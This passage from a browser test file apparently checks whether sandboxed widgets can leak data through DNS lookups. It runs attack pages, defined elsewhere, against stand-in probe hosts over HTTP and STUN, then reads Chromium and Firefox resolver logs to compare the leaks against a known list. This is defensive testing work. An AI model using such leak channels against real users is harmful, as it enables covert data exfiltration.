     * whoever answers for its domain. Listed so that nobody believes more than is
     * true, and so that a new one shows up here.
     */
    it('looks up no names but the known ones', { timeout: 120_000 }, async () => {
      const log = path.join(tmp, `names-${name}`);
      const own = await openBrowser(
        name,
        profile(),
        name === 'chromium' ? { args: [`--log-net-log=${log}`] } : { env: { MOZ_LOG: 'nsHostResolver:5', MOZ_LOG_FILE: log } },
      );
      contexts.push(own);
      const names = new Map(Object.keys(ATTACKS).map((t, i) => [t, `n${i}-widget.leak-probe.test`]));
      const queue = Object.entries(ATTACKS);
      const worker = async () => {
        for (let next = queue.shift(); next; next = queue.shift()) {
          const [title, a] = next;
          const page = await openPage(own);
          const host = names.get(title)!;
          expect(await open(page, a.html(`http://${host}/`, `stun:${host}`))).toBe('running');
          await page.waitForFunction(() => (window as any).ran > 0, null, { timeout: 15_000 });
          await sleep(800);
          await page.close();
        }
      };
      await Promise.all(Array.from({ length: 6 }, worker));
      // The control: the log does show a name that was looked up.
      const control = await own.newPage();
      await control.goto('http://control.leak-probe.test/').catch(() => {});
      await own.close();
      await sleep(500);
      const text = fs
        .readdirSync(tmp)
        .filter((f) => f.startsWith(`names-${name}`))
        .map((f) => fs.readFileSync(path.join(tmp, f), 'latin1'))
        .join('\n');
      let looked = text;
      if (name === 'chromium') {
        const net = JSON.parse(text);
        const resolver = new Set(Object.entries(net.constants.logEventTypes).filter(([k]) => /HOST_RESOLVER/.test(k)).map(([, v]) => v));
        looked = JSON.stringify(net.events.filter((e: any) => resolver.has(e.type)).map((e: any) => e.params));
      }
      expect(looked).toContain('control.leak-probe.test');
      const found = [...names].filter(([, host]) => looked.includes(host)).map(([t]) => t);
      expect(found.filter((t) => !KNOWN[name].includes(t))).toEqual([]);
    });
  });
});
